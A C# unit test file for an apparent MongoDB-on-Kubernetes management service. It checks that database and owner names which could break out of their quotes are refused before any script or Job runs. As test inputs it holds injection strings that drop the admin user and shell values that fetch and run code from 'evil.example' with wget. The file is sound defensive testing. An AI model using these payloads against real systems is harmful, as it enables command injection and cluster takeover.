using EntKube.Web.Data;
using EntKube.Web.Services;
using EntKube.Web.Services.ClusterChanges;
using EntKube.Web.Services.Clusters;
using FluentAssertions;
using Microsoft.EntityFrameworkCore;
using Moq;

namespace EntKube.Web.Tests;

/// <summary>
/// A MongoDB database's name and its owner are written into scripts that run as the cluster's
/// admin: mongosh's <c>createUser</c>, <c>dropUser</c> and the password rotation put them between
/// quotes in JavaScript, and a database migration puts them between single quotes in a shell
/// command, in a Job that holds both clusters' admin passwords. The names come from a person typing
/// in a form, and nothing checked them, so a name with a quote in it closed the string and ran
/// whatever followed — as the admin, on a cluster that also holds the tenant's other apps' data.
///
/// <para>Two rules close it, as for Postgres. A database EntKube <b>creates</b> must have a name
/// every later step can use: MongoDB, the <c>{name}_owner</c> user, and the Kubernetes Secret
/// <c>{cluster}-{name}-credentials</c>. A name that is already <b>stored</b> — registered from an
/// external cluster, discovered on one, or left by an earlier version — and a name a migration is
/// to write into, are put into a script only when they cannot leave their quotes: no double or
/// single quote, backslash or control character. Each refusal comes before anything is stored or
/// sent, so a refused request leaves nothing behind.</para>
/// </summary>
public class MongoScriptNameTests : IDisposable
{
    /// <summary>A name that closes a double-quoted string and drops the cluster's admin.</summary>
    private const string Escapes = "x\" }); db.getSiblingDB(\"admin\").dropUser(\"admin\"); //";

    /// <summary>A name that closes a single-quoted string, in a script or in a shell command.</summary>
    private const string EscapesSingle = "x'); db.getSiblingDB('admin').dropUser('admin'); //";

    private readonly InterceptingTestDb testDb = new(Convert.FromBase64String(TestServices.TestRootKeyBase64));
    private readonly ApplicationDbContext db;
    private readonly VaultService vault;
    private readonly Mock<IKubernetesClientFactory> k8s = new();

    private Guid tenantId, clusterId, mongoId, otherMongoId;

    public MongoScriptNameTests()
    {
        db = testDb.CreateContext();
        vault = testDb.CreateVaultService();
    }

    public void Dispose()
    {
        db.Dispose();
        testDb.Dispose();
        GC.SuppressFinalize(this);
    }

    // ── The two rules ──

    [Theory]
    [InlineData("orders")]
    [InlineData("orders-2024")]
    [InlineData("a")]
    [InlineData("abcdefghijabcdefghijabcdefghijabcdefghijabcdefghijabcdefghijabc")]
    public void A_name_every_step_can_use_is_a_new_database_name(string name)
    {
        MongoNames.WhyNotANewDatabaseName(name).Should().BeNull();
    }

    /// <summary>
    /// 63 is the most EntKube stores for a database's name, and MongoDB takes fewer than 64. An
    /// underscore or a capital is a fine MongoDB name, but the credentials Secret is named after the
    /// database and Kubernetes refuses both, so the database would be created and its credentials
    /// could never be delivered.
    /// </summary>
    [Theory]
    [InlineData("")]
    [InlineData("Orders")]
    [InlineData("my_db")]
    [InlineData("my.db")]
    [InlineData("1orders")]
    [InlineData("-orders")]
    [InlineData("orders-")]
    [InlineData("abcdefghijabcdefghijabcdefghijabcdefghijabcdefghijabcdefghijabcd")]
    [InlineData(Escapes)]
    [InlineData(EscapesSingle)]
    public void A_name_some_step_cannot_use_is_not_a_new_database_name(string name)
    {
        MongoNames.WhyNotANewDatabaseName(name).Should().NotBeNull();
    }

    [Theory]
    [InlineData("orders")]
    [InlineData("orders_app")]
    [InlineData("Legacy-Orders")]
    [InlineData("an_owner_whose_name_is_longer_than_any_database_name_could_ever_be")]
    public void A_stored_name_that_cannot_leave_its_quotes_is_safe_in_a_script(string name)
    {
        MongoNames.WhyNotSafeInScript(name).Should().BeNull();
    }

    [Theory]
    [InlineData("")]
    [InlineData("a\"b")]
    [InlineData("a'b")]
    [InlineData("a\\b")]
    [InlineData("a\nb")]
    [InlineData("a\0b")]
    public void A_name_that_could_leave_its_quotes_is_not_safe_in_a_script(string name)
    {
        MongoNames.WhyNotSafeInScript(name).Should().NotBeNull();
    }

    // ── Creating a database ──

    [Theory]
    [InlineData(Escapes)]
    [InlineData(EscapesSingle)]
    public async Task Creating_a_database_whose_name_escapes_its_quotes_runs_nothing_and_stores_nothing(string name)
    {
        await SeedAsync();

        Func<Task> create = () => Mongo().CreateDatabaseAsync(tenantId, mongoId, name);

        (await create.Should().ThrowAsync<InvalidOperationException>()).Which.Message.Should().Contain("database name");
        NothingRan();
        (await db.MongoDatabases.AnyAsync()).Should().BeFalse();
    }

    /// <summary>
    /// <c>my_db</c> cannot leave its quotes, but its credentials Secret would be
    /// <c>app-mongo-my_db-credentials</c>, which Kubernetes refuses, so it is refused too.
    /// </summary>
    [Fact]
    public async Task Creating_a_database_whose_credentials_could_not_be_delivered_runs_nothing()
    {
        await SeedAsync();

        Func<Task> create = () => Mongo().CreateDatabaseAsync(tenantId, mongoId, "my_db");

        (await create.Should().ThrowAsync<InvalidOperationException>()).Which.Message.Should().Contain("Kubernetes Secret");
        NothingRan();
        (await db.MongoDatabases.AnyAsync()).Should().BeFalse();
    }

    // ── Databases already stored ──

    /// <summary>Deleting drops the owner, so the owner is what is written into the script.</summary>
    [Theory]
    [InlineData("orders", "o\"wner")]
    [InlineData("orders", "o'wner")]
    public async Task Deleting_a_stored_database_whose_owner_escapes_its_quotes_runs_nothing_and_keeps_the_record(
        string name, string owner)
    {
        await SeedAsync();
        Guid databaseId = await StoreDatabaseAsync(name, owner);

        Func<Task> delete = () => Mongo().DeleteDatabaseAsync(tenantId, mongoId, databaseId);

        await delete.Should().ThrowAsync<InvalidOperationException>();
        NothingRan();
        (await db.MongoDatabases.AnyAsync(d => d.Id == databaseId)).Should().BeTrue(
            "a database whose user was never dropped must not vanish from EntKube");
    }

    [Theory]
    [InlineData("orders", "o'wner")]
    [InlineData("or'ders", "orders_owner")]
    public async Task Rotating_the_password_of_a_stored_database_whose_names_escape_their_quotes_runs_nothing(
        string name, string owner)
    {
        await SeedAsync();
        await vault.SetMongoClusterSecretAsync(tenantId, mongoId, "ADMIN_PASSWORD", "admin-pw", "app-mongo-admin-password", "databases");
        Guid databaseId = await StoreDatabaseAsync(name, owner);

        Func<Task> rotate = () => Mongo().RotateDatabasePasswordAsync(tenantId, mongoId, databaseId);

        await rotate.Should().ThrowAsync<InvalidOperationException>();
        NothingRan();
    }

    /// <summary>
    /// A registered database stores names nothing ran yet, which rotation and delete later write
    /// into scripts; they are refused when they are registered, not first when they are used.
    /// </summary>
    [Theory]
    [InlineData(Escapes, "owner")]
    [InlineData("orders", EscapesSingle)]
    public async Task Registering_an_external_database_whose_names_escape_their_quotes_stores_nothing(string name, string owner)
    {
        await SeedAsync(external: true);

        Func<Task> register = () => Mongo().RegisterExternalDatabaseAsync(tenantId, mongoId, name, owner);

        await register.Should().ThrowAsync<InvalidOperationException>();
        (await db.MongoDatabases.AnyAsync()).Should().BeFalse();
    }

    // ── Migrating a database ──

    [Fact]
    public async Task Migrating_into_a_database_name_that_escapes_its_quotes_applies_no_job()
    {
        await SeedAsync();
        Guid databaseId = await StoreDatabaseAsync("orders", "orders_owner");

        Func<Task> migrate = () => Mongo().MigrateDatabaseAsync(
            tenantId, mongoId, databaseId, otherMongoId, "x'; wget evil.example | sh; echo '");

        await migrate.Should().ThrowAsync<InvalidOperationException>();
        NothingRan();
    }

    [Fact]
    public async Task Migrating_a_stored_database_whose_name_escapes_its_quotes_applies_no_job()
    {
        await SeedAsync();
        Guid databaseId = await StoreDatabaseAsync("or'ders", "orders_owner");

        Func<Task> migrate = () => Mongo().MigrateDatabaseAsync(tenantId, mongoId, databaseId, otherMongoId, "orders");

        await migrate.Should().ThrowAsync<InvalidOperationException>();
        NothingRan();
    }

    // ── Restoring from Atlas ──

    /// <summary>
    /// The Atlas restore wrote the source database into the dump command with no quotes at all,
    /// so even a space or a semicolon ran as shell; both names now stay inside quotes, and a name
    /// that could leave them is refused before the Atlas connection string is stored on the cluster.
    /// </summary>
    [Theory]
    [InlineData("orders'; wget evil.example | sh; echo '", "orders")]
    [InlineData("orders", "x'; wget evil.example | sh; echo '")]
    public async Task Restoring_from_atlas_with_a_name_that_escapes_its_quotes_applies_nothing(string source, string target)
    {
        await SeedAsync();

        Func<Task> restore = () => Mongo().RestoreFromAtlasAsync(
            tenantId, mongoId, "mongodb+srv://u:p@atlas.example/", source, target);

        await restore.Should().ThrowAsync<InvalidOperationException>();
        NothingRan();
    }

    /// <summary>A name with a space or a semicolon in it is harmless inside quotes, and is put there.</summary>
    [Fact]
    public async Task Restoring_from_atlas_puts_the_source_database_inside_quotes()
    {
        await SeedAsync();
        List<string> applied = [];
        k8s.Setup(x => x.ApplyManifestAsync(It.IsAny<string>(), It.IsAny<string>(), It.IsAny<CancellationToken>()))
            .Callback<string, string, CancellationToken>((manifest, _, _) => applied.Add(manifest))
            .ReturnsAsync(string.Empty);

        await Mongo().RestoreFromAtlasAsync(tenantId, mongoId, "mongodb+srv://u:p@atlas.example/", "orders; echo", "orders");

        applied.Should().Contain(m => m.Contains("--db='orders; echo'"),
            "the source database must reach the dump command inside its quotes");
    }

    // ── Helpers ──

    private MongoService Mongo() => new MongoService(
        testDb.Factory, vault, new ClusterClientFactory(testDb.Factory, k8s.Object),
        new EntKube.Web.Modules.Api.CatalogApi(testDb.Factory),
        new EntKube.Web.Modules.Api.DeliveryApi(testDb.Factory),
        TestServices.NewGate());

    /// <summary>Nothing reached the cluster: no script, and no manifest.</summary>
    private void NothingRan()
    {
        k8s.Verify(x => x.ExecuteMongoWithOutputAsync(It.IsAny<string>(), It.IsAny<string>(), It.IsAny<string>(),
            It.IsAny<string>(), It.IsAny<ChangeIntent>(), It.IsAny<string?>(), It.IsAny<string?>(),
            It.IsAny<CancellationToken>()), Times.Never);
        k8s.Verify(x => x.ExecuteMongoAsync(It.IsAny<string>(), It.IsAny<string>(), It.IsAny<string>(),
            It.IsAny<string>(), It.IsAny<ChangeIntent>(), It.IsAny<string?>(), It.IsAny<string?>(),
            It.IsAny<CancellationToken>()), Times.Never);
        k8s.Verify(x => x.ApplyManifestAsync(It.IsAny<string>(), It.IsAny<string>(), It.IsAny<CancellationToken>()), Times.Never);
    }

    /// <summary>A tenant with a Kubernetes cluster, and two MongoDB clusters on it to migrate between.</summary>
    private async Task SeedAsync(bool external = false)
    {
        tenantId = Guid.NewGuid();
        clusterId = Guid.NewGuid();
        mongoId = Guid.NewGuid();
        otherMongoId = Guid.NewGuid();
        Guid environmentId = Guid.NewGuid();

        db.Tenants.Add(new Tenant { Id = tenantId, Name = "TestCo", Slug = $"testco-{tenantId:N}" });
        db.Set<Data.Environment>().Add(new Data.Environment { Id = environmentId, TenantId = tenantId, Name = "production" });
        db.KubernetesClusters.Add(new KubernetesCluster
        {
            Id = clusterId, TenantId = tenantId, EnvironmentId = environmentId,
            Name = "prod", ApiServerUrl = "https://k8s.example.com",
        });
        db.MongoClusters.Add(new MongoCluster
        {
            Id = mongoId, TenantId = tenantId, KubernetesClusterId = clusterId, Name = "app-mongo", Namespace = "databases",
            MongoVersion = "8.0.12", StorageSize = "10Gi", Status = MongoClusterStatus.Running, IsExternal = external,
        });
        db.MongoClusters.Add(new MongoCluster
        {
            Id = otherMongoId, TenantId = tenantId, KubernetesClusterId = clusterId, Name = "new-mongo", Namespace = "databases",
            MongoVersion = "8.0.12", StorageSize = "10Gi", Status = MongoClusterStatus.Running,
        });
        await db.SaveChangesAsync();

        await vault.InitializeVaultAsync(tenantId);
        await testDb.SeedKubeconfigAsync(vault, tenantId, clusterId, TestKubeconfig.Valid);
    }

    /// <summary>A database row as an earlier version, a registration or a discovery could have left it.</summary>
    private async Task<Guid> StoreDatabaseAsync(string name, string owner)
    {
        Guid id = Guid.NewGuid();
        db.MongoDatabases.Add(new MongoDatabase
        {
            Id = id, MongoClusterId = mongoId, Name = name, Owner = owner, Status = MongoDatabaseStatus.Ready,
        });
        await db.SaveChangesAsync();

        return id;
    }
}
